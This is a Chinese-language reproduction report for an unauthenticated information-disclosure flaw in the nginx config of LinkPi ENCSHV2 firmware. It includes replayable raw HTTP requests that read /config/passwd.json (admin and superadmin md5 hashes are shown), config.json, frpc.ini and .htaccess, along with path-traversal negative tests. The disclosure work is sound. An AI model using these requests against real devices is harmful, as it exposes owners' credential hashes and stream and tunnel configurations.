# VULN-nginx-config-alias-disclosure —— LinkPi ENCSHV2 20260930 nginx 配置缺陷：`/config/`、`/.htaccess`、`/files/` 等 location 未鉴权（未认证读取口令哈希、设备完整配置、frp/rtmp 配置）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENCSHV2（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:004f78aafe395803dc7f1a26a973f927f7bf488f590a992f78c6bea884413cf8`）
- 组件：`/usr/nginx/conf/web.conf`（与 ENC1 字节一致）
- 根因：
  - nginx 配置把 `/link/webflex/` 作为 webroot，同时用 `alias` 把 `/config/`、`/res/`、`/files/`、`/usb/`、`/timezone/` 等直接映射到文件系统目录，未加任何认证（PHP 的 `.htaccess`/LPH 只作用于 PHP 路由）。
  - `/config/passwd.json` 含 admin/superadmin 的 md5 口令哈希；`/config/config.json` 含完整编码/推流配置；`/config/rproxy/frpc.ini` 含隧道配置。
- 触发：未认证 `GET /config/passwd.json`、`/config/config.json`、`/config/service.json`、`/config/misc/receiver.json`、`/config/rproxy/frpc.ini`、`/.htaccess`；`/files/ /usb/ /res/ /timezone/` 返回 200 JSON autoindex。
- 可观察现象（实测）：
  - 对照：`/dashboard.php` 302 登录；`/config/` 目录列表 403。
  - `/config/passwd.json` 200，含 admin/superadmin 两用户；`md5("admin")` 与 admin 哈希一致。
  - `/config/config.json` 200（38916 字节）；`service.json`、`receiver.json`、`frpc.ini`、`/.htaccess` 均 200。
  - PHP 侧 `Remote::get_net_state` 因来源非回环返回 `禁止访问：仅限本地调用`（反例，说明来源为 192.168.65.1）。
- 证据：`evidence/VULN-nginx-config-alias-disclosure.pcap`（164 帧，sha256 `5377e7bca2f849005c07a6eda2987265acabdfe811d72066b18aaba702003ead`）、`poc/VULN-nginx-config-alias-disclosure.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N）

## 2. 前置条件与边界

- 需要的配置：无。199 固件出厂 `web.conf` 即包含上述 location；nginx 与 php 默认启动。
- 不需要会话、Digest、任何凭据。
- 严重度说明（如实）：出厂默认配置下暴露的凭据多为默认值（RTSP/SRT/RTMP 默认 admin/admin，FRP 为占位 ServerIP），真正外泄的秘密是 `passwd.json` 里 admin/superadmin 的 md5 哈希（可离线爆破，superadmin 在常见字典未命中）以及设备完整配置。一旦部署方改过推流/接收/隧道口令，同一接口直接泄露第三方凭据与流地址，因此按 C:H 计。
- 已测非漏洞（反例）：目录穿越被 nginx 规范化（`/config/../webflex/login.php`、`%2e%2e` 编码、`/config/../etc/passwd` 等均 404，`--path-as-is`）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-encshv2-20260930.zip`（234,676,738 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-encshv2-20260930.zip`，
  Last-Modified 2026-10-29）
  - zip sha256：`417dc7bd33329b286f9dbe321ab4fd2f00f7cdc314366fded3a9987a3275039e`
  - `rootfs.ext4`（Android sparse ext4 v1.0，chunks=4038，磁盘 441.3 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`2ba575538594c33686076551ee87b848a8d874222cd9540398de2701bc20c23e`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4 sha256：`306f3fb6d5998380bfdc7c00b838c66b51d7d534947c349e9b775af9762d9d44`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - Web 文件核对：`/link/webflex` 整棵树与 ENC1 / ENCS1 20260930 **逐字节一致**（`diff -rq` 无差异）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
  - 全树核对（`diff -rq`）：ENCSHV2 rootfs 与 **ENCS1 20260930** rootfs 的差异只在 `/link/config*`
    （`board.json` / `board_fpga.json` / `hardware.json` / `hardware_fpga.json` / `config.json` / `group.json`
    / `fac` 及 `default/` 对应副本；新增 `config_fpga.json`、`config_fpga_bak.json`、`.board.json.swp`；
    ENCS1 独有的 `/link/config/led/` 不在本固件）与 `/link/script/developer/.git/{index,logs/HEAD}`；
    `/link/webflex`、`/link/shell`、`/link/bin/*`、`/usr/nginx`、`/usr/php`、`bin/busybox` 均逐字节一致。
    因此 20 条 VULN 的验证结果与 ENCS1 一致（均 PASS）。
- **镜像**：`linkpi-encshv2:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:004f78aafe395803dc7f1a26a973f927f7bf488f590a992f78c6bea884413cf8`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`
    （即厂商 `/etc/profile` 的值；php-fpm 8.0.28 为动态链接，缺该变量会找不到 `libonig.so.5`）。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）、
    厂商 BusyBox **v1.31.1**（`/qemu-arm-static /bin/busybox` 自述）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与 ENC1 20260930 的差异**（迁移对照用）：
  1. 芯片 SS524V100（ENC1 为 HI3520DV400）；rootfs 为 ext4（稀疏镜像）而非 UBI；
  2. `/link/webflex`（全部 PHP）与 ENC1 逐字节一致 → Web 层漏洞根因原样存在；
  3. BusyBox 是 **v1.31.1**（ENC1 为 1.20.2），`tar` 拒绝 symlink 成员；
  4. `/link/bin/Monitor` 构建不同（ENCSHV2/ENCS1 的 `RPC::initRPC` 只注册 `remote` 对象，
     `gpio` 对象不存在；`JsonRPCServer::call` 的空指针解引用路径仍在，见 `VULN-jsonrpc-null-deref-dos`）；
  5. 有 `/link/script/`（开发者模式 Web 应用 + 示例工程）与 `/link/bin/Scriptor`、`/link/bin/IT6630`；
     `hardware.json` 的 `gpio.type` 默认为 `sysfs`（ENC1 为 himm 分支）。
- **与 ENCS1 20260930 的差异**（本轮迁移对照）：
  1. `/link/config/` 板级配置不同：`fac=ENCSHV2`、`hardware.interfaceV=[HDMI, SDI]`（ENCS1 只有 SDI）、
     `capability.vo2.chip=gs2972`、`gpio.name=gpio4_2` / `gpio.mux=bspmm 0x170F0008 0x1200` / `gpio.index=34`
     （ENCS1 为 `gpio12_5` / `bspmm 0x10FF0114 0x1001` / `101`）；`board.json` 里 SDI 默认走 `Link` 芯片
     （FPGA 板本 `board_fpga.json` 仍为 `fpga` i2c 0x6a）；`config.json` 输入/输出通道顺序不同（HDMI+SDI）；
  2. 本固件新增 `config_fpga.json`、`config_fpga_bak.json`、`/link/config/.board.json.swp`（vim swap，
     含构建机路径）；ENCS1 有的 `/link/config/led/{config.json,dev.json}` 不在本固件；
  3. `/link/webflex`、`/link/shell`、`/link/bin/*`、`/usr/nginx`、`/usr/php`、BusyBox 1.31.1 等逐字节一致。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_encshv2_20260930 linkpi-encshv2:20260930
PORT=$(docker port linkpi_encshv2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-nginx-config-alias-disclosure.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-nginx-config-alias-disclosure \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/` | 403 | 153 |
| 29 | `GET /config/passwd.json` | 200 | 128 |
| 41 | `GET /config/config.json` | 200 | 38916 |
| 61 | `GET /config/service.json` | 200 | 176 |
| 73 | `GET /config/misc/receiver.json` | 200 | 1224 |
| 85 | `GET /config/rproxy/frpc.ini` | 200 | 326 |
| 97 | `GET /.htaccess` | 200 | 136 |
| 109 | `GET /files/` | 200 |  |
| 121 | `GET /usb/` | 200 |  |
| 133 | `GET /res/` | 200 |  |
| 145 | `GET /timezone/` | 200 |  |
| 157 | `GET /link/Local/get_net_state` | 200 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302（UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5a807cf72eab72ada4974f37
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=9f439d485adda70eee93245f5236f770; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /config/` 目录列举 → 403（autoindex 关闭）

```http
GET /config/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5a807cf72eab72ada4974f37
Connection: close
```

**关键响应**：

```http
HTTP/1.1 403 Forbidden
Content-Type: text/html

<html>
<head><title>403 Forbidden</title></head>
<body>
<center><h1>403 Forbidden</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：`GET /config/passwd.json` → 200，admin / superadmin 的 md5

```http
GET /config/passwd.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5a807cf72eab72ada4974f37
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[{"name":"admin","passwd":"21232f297a57a5a743894a0e4a801fc3"},{"name":"superadmin","passwd":"8136684ebace0b40094d37aecf66269f"}]
```

### 第 4 步：触发：`GET /config/config.json` → 200，完整编码/流配置

```http
GET /config/config.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5a807cf72eab72ada4974f37
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
  {
    "id": 0,
    "name": "HDMI",
    "type": "vi",
    "enable": true,
    "enable2": false,
    "encv": {
      "width": 1920,
      "height": 1080,
      "framerate": 30,
      "bitrate": 4000,
      "rcmode": "cbr",
      "lowLatency": false,
      "gop": 2,
      "codec": "h264",
      "profile": "high",
    …
```

### 第 5 步：触发：`GET /config/service.json` → 200，各服务开关

```http
GET /config/service.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5a807cf72eab72ada4974f37
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "telnet":true,
    "ssh":true,
    "php":true,
    "nginx":true,
    "crond":true,
    "onvif":true,
    "ndi":true,
    "sls":true,
    "frp":false,
    "trans":false
}
```

### 第 6 步：触发：`GET /config/rproxy/frpc.ini` → 200，frp 隧道配置

```http
GET /config/rproxy/frpc.ini HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5a807cf72eab72ada4974f37
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/octet-stream

[common]
server_addr = ServerIP
server_port = 7000

[http]
type = tcp
local_port = 80 
remote_port = 7080

[ssh]
type = tcp
local_port = 22
remote_port = 7022

[rtmp]
type = tcp
local_port = 1935 
remote_port = 1935

[rtsp]
type = tcp
local_port = 554 
remote_port = 554

[srt]
type = udp
local_port = 9001
remote_port =…
```

### 第 7 步：触发：静态资源清单 `GET /files/` / `GET /res/` / `GET /timezone/` → 200（只读目录列举）

```http
GET /timezone/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5a807cf72eab72ada4974f37
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
{ "name":"zoneinfo", "type":"directory", "mtime":"Wed, 05 Aug 2026 08:02:06 GMT" },
{ "name":"tzselect.json", "type":"file", "mtime":"Wed, 05 Aug 2026 08:02:06 GMT", "size":41 }
]
```

### 第 8 步：对照：`GET /link/Local/get_net_state` → 200 `禁止访问：仅限本地调用`（远端来源被拒）

```http
GET /link/Local/get_net_state HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5a807cf72eab72ada4974f37
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=a14a6e47f199c192bcfb5fb9dbf10d11; path=/

{
    "data": "",
    "status": "error",
    "msg": "禁止访问：仅限本地调用"
}
```

## 5. 判定依据（证据）

- `evidence/VULN-nginx-config-alias-disclosure.pcap`：**164 帧**；sha256 `5377e7bca2f849005c07a6eda2987265acabdfe811d72066b18aaba702003ead`
- nonce：`RV-5a807cf72eab72ada4974f37`（MANIFEST 同名；PCAP 原始字节出现 **13** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57613`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to /login.php (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/ (directory listing) -> 403: HTTP 403 body='<html>\r\n<head><title>403 Forbidden</title></head>\r\n<body>\r\n<center><h1>403 Forbi'` |
| PASS | `trigger: GET /config/passwd.json -> 200 md5 hashes of admin + superadmin: HTTP 200 users=['admin', 'superadmin'] (md5(admin)=21232f297a57a5a743894a0e4a801fc3 matches admin hash)` |
| PASS | `trigger: GET /config/config.json -> 200 full encoder/stream config with credentials: HTTP 200 bytes=38916` |
| PASS | `trigger: GET /config/service.json -> 200 service flags: HTTP 200 body='{\n    "telnet":true,\n    "ssh":true,\n    "php":true,\n    "nginx":true,\n    "crond":true,\n    "onvif":true,\n    "ndi":tru'` |
| PASS | `trigger: GET /config/misc/receiver.json -> 200 rtmp/srt receiver config: HTTP 200 body='{\n    "rtmp": [\n        {\n            "desc": "Receiver1",\n            "bind": "-1",\n            "auth": false,\n        '` |
| PASS | `trigger: GET /config/rproxy/frpc.ini -> 200 frp tunnel config: HTTP 200 body='[common]\nserver_addr = ServerIP\nserver_port = 7000\n\n[http]\ntype = tcp\nlocal_port = 80 \nremote_port = 7080\n\n[ssh]\ntype = '` |
| PASS | `trigger: GET /.htaccess -> 200 internal auth rewrite rule: HTTP 200 body='location /link {rewrite ^(.*)/link/([a-zA-Z0-9\\_]+)/([a-zA-Z0-9\\_]+)$ $1/link/monitor.php?class=$2&func=$3&verify=true&l'` |
| PASS | `trigger: GET /files/ /usb/ /res/ /timezone/ -> 200 JSON autoindex (no auth): {'/files/': (200, True), '/usb/': (200, True), '/res/': (200, True), '/timezone/': (200, True)}` |
| PASS | `source: PHP sees a non-loopback client address (Remote::get_net_state refuses): HTTP 200 body='{\n    "data": "",\n    "status": "error",\n    "msg": "禁止访问：仅限本地调用"\n}'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 口令哈希的离线爆破。
- 所有 `/config/` 子文件逐条枚举。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-nginx-config-alias-disclosure.md`
